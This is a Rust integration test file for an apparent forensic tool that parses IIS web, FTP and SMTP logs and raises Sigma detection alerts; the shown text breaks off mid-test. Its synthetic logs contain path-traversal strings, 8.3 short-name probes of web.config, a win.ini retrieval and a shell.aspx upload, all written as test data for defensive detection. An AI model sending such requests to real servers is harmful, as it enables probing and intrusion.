// Copyright (C) 2026 Shirofune Security Co., Ltd.
//
// Unless explicitly acquired and licensed from Licensor under another license, the contents of this
// file are subject to the Reciprocal Public License ("RPL") Version 1.5, or subsequent versions as
// allowed by the RPL, and You may not copy or use this file in either source code or executable
// form, except in compliance with the terms and conditions of the RPL.
//
// All software distributed under the RPL is provided strictly on an "AS IS" basis, WITHOUT WARRANTY
// OF ANY KIND, EITHER EXPRESS OR IMPLIED, AND LICENSOR HEREBY DISCLAIMS ALL SUCH WARRANTIES,
// INCLUDING WITHOUT LIMITATION, ANY WARRANTIES OF MERCHANTABILITY, FITNESS FOR A PARTICULAR
// PURPOSE, QUIET ENJOYMENT, OR NON-INFRINGEMENT. See the RPL for specific language governing rights
// and limitations under the RPL.

use serde_json::Value;
use std::{
    collections::BTreeSet,
    fs,
    path::Path,
    process::{Command, Output},
};
use tempfile::tempdir;

fn run(file: &Path, out: &Path, opts: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_juntei"))
        .args(["parse-file", "iis", "-q", "-K", "-f"])
        .arg(file)
        .arg("-o")
        .arg(out)
        .args(opts)
        .output()
        .unwrap()
}
fn success(result: Output) {
    assert!(
        result.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&result.stdout),
        String::from_utf8_lossy(&result.stderr)
    );
}
fn rows(dir: &Path, table: &str, ext: &str) -> Vec<Value> {
    let data = fs::read_to_string(dir.join(format!("IIS-{table}.{ext}"))).unwrap();
    if ext == "json" {
        serde_json::from_str(&data).unwrap()
    } else {
        data.split_terminator('\n')
            .map(|line| serde_json::from_str(line).unwrap())
            .collect()
    }
}

#[test]
fn rotation_fields_utc_and_matching_agree_across_exports() {
    let dir = tempdir().unwrap();
    let file = dir.path().join("custom.log");
    let log = concat!(
        "#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query cs(User-Agent) sc-status\n",
        "2026-01-01 01:02:03 192.0.2.1 GET /docs/.git/ - reader 200\n",
        "broken row\n",
        "\u{feff}#Fields: sc-status cs-uri-stem cs-uri-query cs-method date time cs-bytes s-computername\n",
        "404 /search q=%E2%80%9Chello%E2%80%9D GET 2026-01-01 01:02:04 23 web01\n",
        "#Fields: cs-uri-stem cs-method\n",
        "/untimed GET\n"
    );
    fs::write(&file, log).unwrap();
    let out = dir.path().join("out");
    for ext in ["jsonl", "json", "csv"] {
        let result = run(
            &file,
            &out,
            &["--sigma", "--computer", "collector", "-t", ext],
        );
        assert!(String::from_utf8_lossy(&result.stdout).contains("Malformed rows skipped: 1"));
        success(result);
        if ext == "csv" {
            let mut r = csv::Reader::from_path(out.join("IIS-Requests.csv")).unwrap();
            assert_eq!(
                r.deserialize::<std::collections::HashMap<String, String>>()
                    .map(|r| r.unwrap()["SourceLine"].clone())
                    .collect::<Vec<_>>(),
                ["2", "5", "7"]
            );
            continue;
        }
        let records = rows(&out, "Requests", ext);
        assert_eq!(records.len(), 3);
        assert_eq!(records[0]["Comp"], "collector");
        assert_eq!(records[0]["Timestamp"], "2026-01-01T01:02:03Z");
        assert_eq!(records[0]["SourceFile"], "custom.log");
        assert_eq!(records[1]["ServerComputer"], "web01");
        assert_eq!(records[1]["BytesReceived"], "23");
        assert_eq!(records[1]["SourceLine"], 5);
        assert!(records[2]["Timestamp"].is_null());
        let matches = rows(&out, "SigmaAlerts", ext);
        assert!(matches.iter().any(|r| r["RuleTitle"]
            == "Source Code Enumeration Detection by Keyword"
            && r["SourceLine"] == 2
            && r["RuleAuthor"].is_string()));
        assert!(!matches.iter().any(|r| r["SourceLine"] == 5));
    }
    success(run(&file, &out, &["-C", "-t", "jsonl"]));
    assert!(!out.join("IIS-SigmaAlerts.jsonl").exists());
    assert_eq!(fs::read_to_string(file).unwrap(), log);
}

/// IIS2Bleed (CVE-2026-145705) as documented by iis2bleed.com and Elastic: client A requests
/// `web.config` by its 8.3 short name (404, Win32 status 0) and then gets a 206 range reply with
/// Win32 status 998. B only makes ordinary range requests, C guesses a short name that doesn't
/// exist (Win32 status 2), D's address is not logged, and A's last reply arrives more than
/// five minutes after staging.
const IIS2BLEED_LOG: &str = concat!(
    "#Software: Microsoft Internet Information Services 10.0\n",
    "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip cs-version sc-status sc-substatus sc-win32-status\n",
    "2026-12-10 16:21:38 192.0.2.10 GET /assets/logo.png - 443 198.51.100.10 HTTP/2 200 0 0\n",
    "2026-12-10 16:21:39 192.0.2.10 GET /WEB~1.CON - 443 198.51.100.10 HTTP/2 404 0 0\n",
    "2026-12-10 16:21:39 192.0.2.10 GET /WEB~1.CON - 443 198.51.100.10 HTTP/2 404 0 0\n",
    "2026-12-10 16:21:44 192.0.2.10 GET /assets/logo.png - 443 198.51.100.10 HTTP/2 206 0 998\n",
    "2026-12-10 16:21:50 192.0.2.10 GET /media/intro.mp4 - 443 198.51.100.20 HTTP/2 206 0 0\n",
    "2026-12-10 16:22:00 192.0.2.10 GET /WEB~2.CON - 443 198.51.100.30 HTTP/2 404 0 2\n",
    "2026-12-10 16:22:05 192.0.2.10 GET /media/intro.mp4 - 443 198.51.100.30 HTTP/2 206 0 0\n",
    "2026-12-10 16:22:10 192.0.2.10 GET /web~1.con - 443 - HTTP/2 404 0 0\n",
    "2026-12-10 16:22:11 192.0.2.10 GET /media/intro.mp4 - 443 - HTTP/2 206 0 0\n",
    "2026-12-10 16:31:00 192.0.2.10 GET /assets/logo.png - 443 198.51.100.10 HTTP/2 206 0 0\n",
);
const SHORT_NAME_RULE: &str = "460d1c7a-c03f-453d-a63d-14299ab913ae";
const NOACCESS_RULE: &str = "400eee67-cd0f-490c-bcc3-7fd1aadd0cad";
const IIS2BLEED_CORRELATION: &str = "fdac4a89-1a1d-4875-ac74-fdb3b7a126ed";

fn alert_lines(out: &Path) -> BTreeSet<(String, u64)> {
    rows(out, "SigmaAlerts", "jsonl")
        .iter()
        .map(|r| {
            (
                r["RuleID"].as_str().unwrap().to_owned(),
                r["SourceLine"].as_u64().unwrap(),
            )
        })
        .collect()
}

fn expected(alerts: &[(&str, &[u64])]) -> BTreeSet<(String, u64)> {
    alerts
        .iter()
        .flat_map(|(id, lines)| lines.iter().map(|l| (id.to_string(), *l)))
        .collect()
}

#[test]
fn path_query_confusion_is_independent_of_status_and_preserves_the_w3c_boundary() {
    const PATH_QUERY: &str = "7600fe76-4616-4cff-882a-5c8908da88a9";
    const NEMESIIS: &str = "6e0d62a8-4a46-4216-980f-49575ab1705b";
    const TRAVERSAL: &str = "69d8ae92-5b1d-4dee-ad1b-4d08eac8ae67";
    let log = r"#Fields: cs-method cs-uri-stem cs-uri-query cs-username sc-status
GET /docs/guide - - 302
GET /docs/guide/ - - 200
GET /docs/guide/?\..\\ ref=home - 200
GET /docs/guide/ %5c..%5C%5C?ref=home - 404
GET /docs/guide/ %5c%2E.%5c\ analyst 403
GET /docs/guide%252f%253F%255C%252e%252E%255C%255c - - 500
GET /docs/guide/ %u005c.%u002e%u005c%u005C - 200
GET /docs/search next=/docs/guide/?%5c..%5c%5c - 200
GET /docs/guide/ ref=%5c..%5c%5c - 200
GET /docs/guide/ %5c.%5c%5c - 200
GET /docs/guide/ %5c..sibling%5c%5c - 200
GET /WebResource.axd d=abc - 200
GET /docs/guide\..\folder - - 404
GET /aspnet_webadmin/?\..\\ - - 404
#Fields: cs-uri-stem cs-method
/docs/guide/?\..\\ GET
/docs/..a\ GET
/docs/..?\ GET
/docs/?\..\.. GET
/docs\..\guide/?\..\\ GET
/docs/?\..\\notes\..\guide GET
/docs\..\guide/?%5c..%5c%5c GET
/docs/?\..\%5C GET
/docs/?\..\\..\guide GET
/docs/?\..\\only GET
";
    let dir = tempdir().unwrap();
    let root = dir.path();
    fs::write(root.join("sample.log"), log).unwrap();
    let out = root.join("out");
    success(run(
        &root.join("sample.log"),
        &out,
        &["-t", "jsonl", "--sigma"],
    ));
    let hits = alert_lines(&out);
    let alerts = rows(&out, "SigmaAlerts", "jsonl");
    // Backslash traversal alone should not misattribute this pattern to NemesIIS.
    // Keep independent indicators before or after the boundary, even when
    // the two sequences share a separator or use different encodings.
    assert_eq!(
        hits,
        expected(&[
            (PATH_QUERY, &[4, 5, 6, 7, 8, 15, 17, 21, 22, 23, 24, 25, 26]),
            (NEMESIIS, &[14, 15, 19, 20, 21, 22, 23, 25]),
            // %u002e is an IIS-only encoding of a dot, used to evade path checks.
            (TRAVERSAL, &[8]),
        ])
    );
    let split = alerts.iter().find(|a| a["SourceLine"] == 5).unwrap();
    assert_eq!(split["URIStem"], "/docs/guide/");
    assert_eq!(split["URIQuery"], "%5c..%5C%5C?ref=home");
    assert_eq!(split["Status"], "404");
    assert_eq!(split["Level"], "high");
}

#[test]
fn iis2bleed_short_names_noaccess_replies_and_their_correlation() {
    let dir = tempdir().unwrap();
    let file = dir.path().join("u_ex261210.log");
    fs::write(&file, IIS2BLEED_LOG).unwrap();
    let out = dir.path().join("out");
    success(run(&file, &out, &["-t", "jsonl", "--sigma"]));
    assert_eq!(
        alert_lines(&out),
        expected(&[
            // Every config short name, in any case, guessed or not.
            (SHORT_NAME_RULE, &[4, 5, 8, 10]),
            (NOACCESS_RULE, &[6]),
            // Only A staged an existing name and got a range reply less than five minutes later.
            (IIS2BLEED_CORRELATION, &[4, 5, 6]),
        ])
    );
    let alerts = rows(&out, "SigmaAlerts", "jsonl");
    // The correlation's base rules are not alerts on their own.
    assert!(alerts.iter().all(|r| r["Level"] == "high"));
    let correlation = alerts
        .iter()
        .find(|r| r["RuleID"] == IIS2BLEED_CORRELATION)
        .unwrap();
    assert!(
        correlation["RuleAuthor"]
            .as_str()
            .unwrap()
            .contains("Equixly")
    );
    assert!(
        correlation["RuleSource"]
            .as_str()
            .unwrap()
            .ends_with("rules/yamato/iis2bleed_staging_then_partial_content.yml")
    );
    // Correlation alerts follow the single-request alerts, in request order.
    let tail: Vec<_> = alerts[alerts.len() - 3..]
        .iter()
        .map(|r| r["SourceLine"].as_u64().unwrap())
        .collect();
    assert_eq!(tail, [4, 5, 6]);
}

#[test]
fn iis2bleed_uses_elapsed_time_and_expires_at_exactly_five_minutes() {
    let dir = tempdir().unwrap();
    let file = dir.path().join("u_ex261210.log");
    let out = dir.path().join("out");
    fs::write(
        &file,
        concat!(
            "#Fields: date time c-ip cs-method cs-uri-stem sc-status sc-win32-status\n",
            "2026-12-10 12:04:59 192.0.2.1 GET /WEB~1.CON 404 0\n",
            "2026-12-10 12:05:00 192.0.2.1 GET /movie 206 0\n",
            "2026-12-10 12:09:58 192.0.2.1 GET /movie 206 0\n",
            "2026-12-10 12:09:59 192.0.2.1 GET /movie 206 0\n",
        ),
    )
    .unwrap();
    success(run(&file, &out, &["-t", "jsonl", "--sigma"]));
    let lines: Vec<_> = rows(&out, "SigmaAlerts", "jsonl")
        .iter()
        .filter(|r| r["RuleID"] == IIS2BLEED_CORRELATION)
        .map(|r| r["SourceLine"].as_u64().unwrap())
        .collect();
    // The requests at +1 s and +299 s match. The one at +300 s does not.
    assert_eq!(lines, [2, 3, 4]);
}

#[test]
fn iis2bleed_requires_order_and_the_same_server_and_site() {
    let dir = tempdir().unwrap();
    let file = dir.path().join("central.log");
    let out = dir.path().join("out");
    let mut log = String::from(
        "#Fields: date time c-ip s-computername s-ip s-sitename cs-method cs-uri-stem sc-status sc-win32-status\n",
    );
    for (client, second, server, ip, site, status) in [
        // An ordinary range response before a short-name request is not a sequence.
        (1, 1, "web1", 1, 1, 206),
        (1, 2, "web1", 1, 1, 404),
        // Don't pair different servers, addresses, or sites behind one client IP.
        (2, 1, "web1", 1, 1, 404),
        (2, 2, "web2", 1, 1, 206),
        (3, 1, "web1", 1, 1, 404),
        (3, 2, "web1", 2, 1, 206),
        (4, 1, "web1", 1, 1, 404),
        (4, 2, "web1", 1, 2, 206),
        // Logs need not arrive in time order. Only the middle two requests contribute.
        (5, 1, "web1", 1, 1, 206),
        (5, 3, "WEB1", 1, 1, 206),
        (5, 2, "web1", 1, 1, 404),
        (5, 4, "web1", 1, 1, 404),
    ] {
        let path = if status == 404 {
            "/WEB~1.CON"
        } else {
            "/movie"
        };
        log.push_str(&format!(
            "2026-12-10 12:01:{second:02} 192.0.2.{client} {server} 198.51.100.{ip} W3SVC{site} GET {path} {status} 0\n"
        ));
    }
    fs::write(&file, log).unwrap();
    success(run(&file, &out, &["--sigma", "-t", "jsonl"]));
    let alerts = rows(&out, "SigmaAlerts", "jsonl");
    let lines = |id: &str| {
        alerts
            .iter()
            .filter(|r| r["RuleID"] == id)
            .map(|r| r["SourceLine"].as_u64().unwrap())
            .collect::<Vec<_>>()
    };
    assert_eq!(lines(SHORT_NAME_RULE), [3, 4, 6, 8, 12, 13]);
    assert_eq!(lines(IIS2BLEED_CORRELATION), [11, 12]);
}

#[test]
fn iis2bleed_follows_rotations_without_joining_unrelated_sparse_logs() {
    let dir = tempdir().unwrap();
    let input = dir.path().join("input");
    let out = dir.path().join("out");
    for (folder, filename, host, status) in [
        ("server1/W3SVC1", "a.log", "-", 404),
        ("server2/W3SVC1", "b.log", "-", 206),
        ("server1/W3SVC2", "b.log", "-", 206),
        ("server1/W3SVC1", "c.log", "-", 206),
        ("central", "u_ex1.log", "one.example", 404),
        ("central", "u_ex2.log", "two.example", 206),
    ] {
        let folder = input.join(folder);
        fs::create_dir_all(&folder).unwrap();
        let (time, path) = if status == 404 {
            ("01", "/WEB~1.CON")
        } else {
            ("02", "/movie")
        };
        fs::write(
            folder.join(filename),
            format!(
                "#Fields: date time c-ip cs-host cs-method cs-uri-stem sc-status sc-win32-status\n\
             2026-12-10 12:01:{time} 192.0.2.1 {host} GET {path} {status} 0\n"
            ),
        )
        .unwrap();
    }
    success(
        Command::new(env!("CARGO_BIN_EXE_juntei"))
            .args(["parse-file", "iis", "--sigma", "-t", "jsonl", "-d"])
            .arg(&input)
            .arg("-o")
            .arg(&out)
            .output()
            .unwrap(),
    );
    let alerts = rows(&out, "SigmaAlerts", "jsonl");
    let sources: Vec<_> = alerts
        .iter()
        .filter(|r| r["RuleID"] == IIS2BLEED_CORRELATION)
        .map(|r| r["SourceFile"].as_str().unwrap())
        .collect();
    assert_eq!(sources, ["server1/W3SVC1/a.log", "server1/W3SVC1/c.log"]);
}

#[test]
fn overlapping_base_rules_count_and_report_each_request_once() {
    let dir = tempdir().unwrap();
    let file = dir.path().join("requests.log");
    let out = dir.path().join("out");
    let rules = dir.path().join("rules.yml");
    let mut yaml = String::from(
        r#"title: Media
name: media
logsource: {category: webserver}
detection:
  selection: {cs-uri-stem|startswith: /media/}
  condition: selection
---
title: Download
name: download
logsource: {category: webserver}
detection:
  selection: {cs-method: GET}
  condition: selection
"#,
    );
    for (kind, condition) in [
        ("event_count", "  condition: {eq: 2}\n"),
        ("value_count", "  condition: {field: cs-uri-stem, gte: 2}\n"),
        ("temporal", ""),
        ("temporal_ordered", ""),
    ] {
        yaml.push_str(&format!(
            "---\ntitle: {kind}\ncorrelation:\n  type: {kind}\n  rules: [media, download]\n  group-by: c-ip\n  timespan: 5m\n{condition}"
        ));
    }
    fs::write(&rules, yaml).unwrap();
    fs::write(
        &file,
        "#Fields: date time c-ip cs-method cs-uri-stem sc-status\n\
        2026-12-10 12:01:01 192.0.2.1 GET /media/a 200\n\
        2026-12-10 12:01:02 192.0.2.2 GET /media/a 200\n\
        2026-12-10 12:01:02 192.0.2.2 GET /media/b 200\n",
    )
    .unwrap();
    success(run(
        &file,
        &out,
        &["--sigma-rules", rules.to_str().unwrap(), "-t", "jsonl"],
    ));
    let alerts = rows(&out, "SigmaAlerts", "jsonl");
    for kind in ["event_count", "value_count", "temporal", "temporal_ordered"] {
        let lines: Vec<_> = alerts
            .iter()
            .filter(|r| r["RuleTitle"] == kind)
            .map(|r| r["SourceLine"].as_u64().unwrap())
            .collect();
        assert_eq!(lines, [3, 4], "{kind}");
    }
}

#[test]
fn overlapping_steps_can_use_only_distinct_requests() {
    let dir = tempdir().unwrap();
    let file = dir.path().join("requests.log");
    let out = dir.path().join("out");
    let rules = dir.path().join("rules.yml");
    let mut yaml = String::new();
    for (name, selection) in [
        ("media", "cs-uri-stem|startswith: /media/"),
        ("download", "cs-method: GET"),
        ("metadata", "cs-method: HEAD"),
    ] {
        yaml.push_str(&format!(
            "---\ntitle: {name}\nname: {name}\nlogsource: {{category: webserver}}\ndetection:\n  selection: {{{selection}}}\n  condition: selection\n"
        ));
    }
    for kind in ["temporal", "temporal_ordered"] {
        yaml.push_str(&format!(
            "---\ntitle: {kind}\ncorrelation:\n  type: {kind}\n  rules: [media, download, metadata]\n  group-by: c-ip\n  timespan: 5m\n"
        ));
    }
    fs::write(&rules, yaml).unwrap();
    // Client 1 has three requests but only one for the first two steps.
    // Client 2 can match by using the first request as the second step.
    // Client 3 can also match in order.
    fs::write(
        &file,
        "#Fields: date time c-ip cs-method cs-uri-stem sc-status\n\
        2026-12-10 12:01:01 192.0.2.1 GET /media/a 200\n\
        2026-12-10 12:01:02 192.0.2.1 HEAD /a 200\n\
        2026-12-10 12:01:03 192.0.2.1 HEAD /b 200\n\
        2026-12-10 12:01:01 192.0.2.2 GET /media/a 200\n\
        2026-12-10 12:01:02 192.0.2.2 POST /media/b 200\n\
        2026-12-10 12:01:03 192.0.2.2 HEAD /c 200\n\
        2026-12-10 12:01:01 192.0.2.3 POST /media/a 200\n\
        2026-12-10 12:01:02 192.0.2.3 GET /media/b 200\n\
        2026-12-10 12:01:03 192.0.2.3 HEAD /c 200\n",
    )
    .unwrap();
    success(run(
        &file,
        &out,
        &["--sigma-rules", rules.to_str().unwrap(), "-t", "jsonl"],
    ));
    let alerts = rows(&out, "SigmaAlerts", "jsonl");
    let lines = |kind: &str| {
        alerts
            .iter()
            .filter(|r| r["RuleTitle"] == kind)
            .map(|r| r["SourceLine"].as_u64().unwrap())
            .collect::<Vec<_>>()
    };
    assert_eq!(lines("temporal"), [5, 6, 7, 8, 9, 10]);
    assert_eq!(lines("temporal_ordered"), [8, 9, 10]);
}

#[test]
fn custom_correlations_refer_to_bundled_rules_by_id() {
    let dir = tempdir().unwrap();
    let file = dir.path().join("u_ex261210.log");
    fs::write(&file, IIS2BLEED_LOG).unwrap();
    let rules = dir.path().join("rules");
    fs::create_dir(&rules).unwrap();
    let correlation = |generate: bool| {
        format!(
            "title: Repeated short-name requests\nid: 6f0e0e7e-0000-4000-8000-000000000001\ncorrelation:\n  type: event_count\n  rules:\n    - {SHORT_NAME_RULE}\n  group-by:\n    - c-ip\n  timespan: 1h\n  condition:\n    gte: 2\n  generate: {generate}\nlevel: critical\n"
        )
    };
    // Event-log correlations and their base rules don't apply to IIS and are skipped.
    fs::write(
        rules.join("windows.yml"),
        "title: Failed logons\ncorrelation:\n  type: event_count\n  rules:\n    - Failed logon\n  timespan: 1h\n  condition:\n    gte: 1\n---\ntitle: Failed logon\nlogsource:\n  product: windows\n  service: security\ndetection:\n  selection:\n    EventID: 4625\n  condition: selection\n",
    )
    .unwrap();
    for (generate, short_name_alerts) in [(true, &[4, 5, 8, 10][..]), (false, &[][..])] {
        fs::write(rules.join("repeated.yml"), correlation(generate)).unwrap();
        let out = dir.path().join(format!("out-{generate}"));
        success(run(
            &file,
            &out,
            &["-t", "jsonl", "--sigma-rules", rules.to_str().unwrap()],
        ));
        // Only A requested a short name twice. D's requests have no address to group by.
        // Without `generate: true`, the referenced rule only feeds the correlation.
        assert_eq!(
            alert_lines(&out),
            expected(&[
                (SHORT_NAME_RULE, short_name_alerts),
                (NOACCESS_RULE, &[6]),
                (IIS2BLEED_CORRELATION, &[4, 5, 6]),
                ("6f0e0e7e-0000-4000-8000-000000000001", &[4, 5]),
            ]),
            "generate: {generate}"
        );
    }
}

#[test]
fn correlations_use_registered_rule_names_even_when_the_named_rule_has_no_hits() {
    let dir = tempdir().unwrap();
    let file = dir.path().join("access.log");
    let rules = dir.path().join("rules.yml");
    let successes = r#"title: Sign-in succeeded
name: signin
logsource: {category: webserver}
detection:
  selection: {sc-status: 200}
  condition: selection
---
title: signin
name: denial
logsource: {category: webserver}
detection:
  selection: {sc-status: 403}
  condition: selection
---
title: Two successes
correlation:
  type: event_count
  rules: signin
  group-by: c-ip
  timespan: 5m
  condition: {gte: 2}
"#;
    let denials = r#"---
title: Two denials
correlation:
  type: event_count
  rules: denial
  generate: true
  group-by: c-ip
  timespan: 5m
  condition: {gte: 2}
"#;
    for (name, additional, status, expected) in [
        // A shadowed title is still an independent detection.
        ("standalone", "", 403, vec!["signin", "signin"]),
        // Even when denials feed a second correlation, they are never successes.
        (
            "denied",
            denials,
            403,
            vec!["signin", "signin", "Two denials", "Two denials"],
        ),
        (
            "granted",
            denials,
            200,
            vec!["Two successes", "Two successes"],
        ),
    ] {
        fs::write(&rules, format!("{successes}{additional}")).unwrap();
        fs::write(
            &file,
            format!(
                "#Fields: date time c-ip cs-method cs-uri-stem sc-status\n\
                 2026-12-10 01:00:00 192.0.2.1 GET /login {status}\n\
                 2026-12-10 01:00:01 192.0.2.1 GET /login {status}\n"
            ),
        )
        .unwrap();
        let out = dir.path().join(name);
        success(run(
            &file,
            &out,
            &["--sigma-rules", rules.to_str().unwrap(), "-t", "jsonl"],
        ));
        let alerts = rows(&out, "SigmaAlerts", "jsonl");
        let titles: Vec<_> = alerts
            .iter()
            .map(|r| r["RuleTitle"].as_str().unwrap())
            .collect();
        assert_eq!(titles, expected);
        assert!(alerts.iter().all(|r| r["RuleID"].is_null()));
    }
}

#[test]
fn legacy_title_aliases_keep_only_complete_ordered_evidence() {
    let dir = tempdir().unwrap();
    let file = dir.path().join("access.log");
    let rules = dir.path().join("legacy.yml");
    let out = dir.path().join("out");
    fs::write(
        &file,
        "#Fields: date time c-ip cs-method cs-uri-stem sc-status\n\
         2026-12-10 01:00:00 192.0.2.1 GET /end 200\n\
         2026-12-10 01:00:01 192.0.2.1 GET /start 200\n\
         2026-12-10 01:00:02 192.0.2.1 GET /end 200\n\
         2026-12-10 01:04:00 192.0.2.1 GET /start 200\n",
    )
    .unwrap();
    fs::write(
        &rules,
        r#"title: Begin
name: open_request
logsource: {category: webserver}
detection:
  selection: {cs-uri-stem: /start}
  condition: selection
---
title: End
name: Begin
logsource: {category: webserver}
detection:
  selection: {cs-uri-stem: /end}
  condition: selection
---
title: Session pair
id: 204121e1-9021-4814-821f-ccc34e4b2801
correlation:
  type: temporal_ordered
  rules: [Begin, End]
  aliases:
    client: {Begin: c-ip, End: c-ip}
  group-by: client
  timespan: 5m
"#,
    )
    .unwrap();
    success(run(
        &file,
        &out,
        &["--sigma-rules", rules.to_str().unwrap(), "-t", "jsonl"],
    ));
    assert_eq!(
        alert_lines(&out),
        expected(&[("204121e1-9021-4814-821f-ccc34e4b2801", &[3, 4])])
    );
}

#[test]
fn custom_rules_enable_scan_and_leave_old_tables_intact_on_compile_error() {
    let dir = tempdir().unwrap();
    let file = dir.path().join("sample.log");
    let out = dir.path().join("out");
    fs::write(&file, "#Fields: cs-uri-stem sc-status\n/demo 200\n").unwrap();
    let rule = dir.path().join("rule.yml");
    fs::write(&rule,"title: Test\nlogsource: { category: webserver }\ndetection:\n  selection: {sc-status: 200}\n  condition: selection\n").unwrap();
    success(run(
        &file,
        &out,
        &["--sigma-rules", rule.to_str().unwrap(), "-t", "jsonl"],
    ));
    assert!(
        rows(&out, "SigmaAlerts", "jsonl")
            .iter()
            .any(|r| r["RuleTitle"] == "Test")
    );
    fs::write(&rule, "[invalid").unwrap();
    assert!(
        !run(
            &file,
            &out,
            &["-C", "--sigma-rules", rule.to_str().unwrap(), "-t", "jsonl"]
        )
        .status
        .success()
    );
    assert!(
        rows(&out, "SigmaAlerts", "jsonl")
            .iter()
            .any(|r| r["RuleTitle"] == "Test")
    );
}

#[test]
fn recovery_after_oversized_lines_and_exclusion_of_non_http_logs() {
    let dir = tempdir().unwrap();
    let file = dir.path().join("sample.log");
    let out = dir.path().join("out");
    fs::write(
        &file,
        format!("#Fields: cs-uri-stem\n/{}\n/ok\n", "a".repeat(1024 * 1024)),
    )
    .unwrap();
    success(run(&file, &out, &["-t", "jsonl"]));
    assert_eq!(rows(&out, "Requests", "jsonl")[0]["SourceLine"], 3);
    for (header, error) in [
        (
            "#Software: Microsoft Internet Information Services FTP\n#Fields: cs-uri-stem",
            "FTP, SMTP and NNTP logs are not supported",
        ),
        (FTP_HEADER, "FTP, SMTP and NNTP logs are not supported"),
        (
            "#Fields: cs-uri s-reason sc-status",
            "No supported IIS W3C logs",
        ),
    ] {
        fs::write(&file, format!("{header}\n/x\n")).unwrap();
        let result = run(&file, &out, &["-t", "jsonl", "-C"]);
        assert!(!result.status.success());
        assert!(String::from_utf8_lossy(&result.stderr).contains(error));
        assert_eq!(rows(&out, "Requests", "jsonl")[0]["SourceLine"], 3);
    }
}

/// The header of an IIS 10 FTP site log with the default fields. Its `#Software` line is the
/// same as a web site's.
const FTP_HEADER: &str = concat!(
    "#Software: Microsoft Internet Information Services 10.0\n",
    "#Version: 1.0\n",
    "#Date: 2026-12-09 00:00:00\n",
    "#Fields: date time c-ip cs-username s-ip s-port cs-method cs-uri-stem sc-status ",
    "sc-win32-status sc-substatus x-session x-fullpath"
);

fn ftp_log() -> String {
    format!(
        "{FTP_HEADER}\n{}",
        concat!(
            "2026-12-09 00:00:01 192.0.2.10 - 192.0.2.1 21 USER administrator 331 0 0 ",
            "1b2c3d4e-0000-0000-0000-000000000001 -\n",
            // HOST selects an FTP virtual host.
            "2026-12-09 00:00:01 192.0.2.10 - 192.0.2.1 21 HOST ftp.example.com 220 0 0 ",
            "1b2c3d4e-0000-0000-0000-000000000001 -\n",
            "2026-12-09 00:00:02 192.0.2.10 user1 192.0.2.1 21 RETR /../../Windows/win.ini 550 2 0 ",
            "1b2c3d4e-0000-0000-0000-000000000001 /../../Windows/win.ini\n"
        )
    )
}

/// An IIS 6 FTP log. Downloads are `sent` and uploads `created`.
const IIS6_FTP_LOG: &str = concat!(
    "#Software: Microsoft Internet Information Services 6.0\n",
    "#Fields: time c-ip cs-method cs-uri-stem sc-status\n",
    "00:00:01 192.0.2.10 [1]USER anonymous 331\n",
    "00:00:02 192.0.2.10 [1]sent /site/.git/config 226\n",
    "00:00:03 192.0.2.10 [1]created /wwwroot/shell.aspx 226\n",
);
/// An IIS SMTP log, which uses the same W3C format and `ex` filenames.
const SMTP_LOG: &str = concat!(
    "#Software: Microsoft Internet Information Services 6.0\n",
    "#Fields: time c-ip cs-method cs-uri-stem sc-status\n",
    "00:00:01 192.0.2.20 EHLO - 250\n",
    "00:00:02 192.0.2.20 MAIL - 250\n",
    "00:00:03 192.0.2.20 RCPT - 250\n",
    "00:00:04 192.0.2.20 DATA - 250\n",
    "00:00:05 192.0.2.20 QUIT - 240\n",
);

#[test]
fn ftp_and_smtp_logs_are_skipped_by_folder_or_rows() {
    let dir = tempdir().unwrap();
    let logs = dir.path().join("evidence/inetpub/logs/LogFiles");
    let write = |path: &str, data: &str| {
        let path = logs.join(path);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, data).unwrap();
    };
    write(
        "W3SVC1/u_ex261209.log",
        "#Fields: date time cs-method cs-uri-stem sc-status\n2026-12-09 00:00:05 GET /index.aspx 200\n",
    );
    write("FTPSVC2/u_ex261209.log", &ftp_log());
    // IIS 6 logged FTP without the x- fields, so only its folder identifies it.
    write(
        "MSFTPSVC1/ex081209.log",
        "#Software: Microsoft Internet Information Services 6.0\n#Fields: time c-ip cs-method cs-uri-stem sc-status\n00:00:01 192.0.2.10 [1]USER anonymous 331\n",
    );
    write("SMTPSVC1/ex261209.log", SMTP_LOG);
    // Copies outside their folders: the FTP fields, the IIS 6 connection IDs and the SMTP
    // commands identify them.
    write("copied/u_ex261209.log", &ftp_log());
    write("copied/ex081209.log", IIS6_FTP_LOG);
    write("copied/ex261208.log", SMTP_LOG);
    let out = dir.path().join("out");
    let result = Command::new(env!("CARGO_BIN_EXE_juntei"))
        .args(["parse-file", "iis", "-q", "-K", "-t", "jsonl", "-d"])
        .arg(dir.path().join("evidence"))
        .arg("-o")
        .arg(&out)
        .output()
        .unwrap();
    assert!(String::from_utf8_lossy(&result.stdout).contains("IIS W3C logs: 1\n"));
    success(result);
    let requests = rows(&out, "Requests", "jsonl");
    assert_eq!(requests.len(), 1);
    assert_eq!(
        requests[0]["SourceFile"],
        "inetpub/logs/LogFiles/W3SVC1/u_ex261209.log"
    );
    for file in [
        "FTPSVC2/u_ex261209.log",
        "MSFTPSVC1/ex081209.log",
        "SMTPSVC1/ex261209.log",
        "copied/u_ex261209.log",
        "copied/ex081209.log",
        "copied/ex261208.log",
    ] {
        let result = run(&logs.join(file), &out, &["-t", "jsonl", "-C", "--sigma"]);
        assert!(!result.status.success(), "{file}");
        assert!(
            String::from_utf8_lossy(&result.stderr)
                .contains("FTP, SMTP and NNTP logs are not supported"),
            "{file}"
        );
    }

    // On a host with only FTP logs, the IIS task is skipped rather than failed.
    let evidence = dir.path().join("ftp-only");
    let drive = evidence.join("FTP01_F.IIS/uploads/auto/C%3A");
    fs::create_dir_all(drive.join("Windows/System32")).unwrap();
    for folder in ["FTPSVC2", "copied"] {
        let path = drive.join("inetpub/logs/LogFiles").join(folder);
        fs::create_dir_all(&path).unwrap();
        fs::write(path.join("u_ex261209.log"), ftp_log()).unwrap();
    }
    let parsed = dir.path().join("parsed");
    success(
        Command::new(env!("CARGO_BIN_EXE_juntei"))
            .args(["auto-parse", "-q", "-K", "-T", "2", "--sigma", "-d"])
            .arg(&evidence)
            .arg("-o")
            .arg(&parsed)
            .output()
            .unwrap(),
    );
    let manifest: Value =
        serde_json::from_str(&fs::read_to_string(parsed.join("manifest.json")).unwrap()).unwrap();
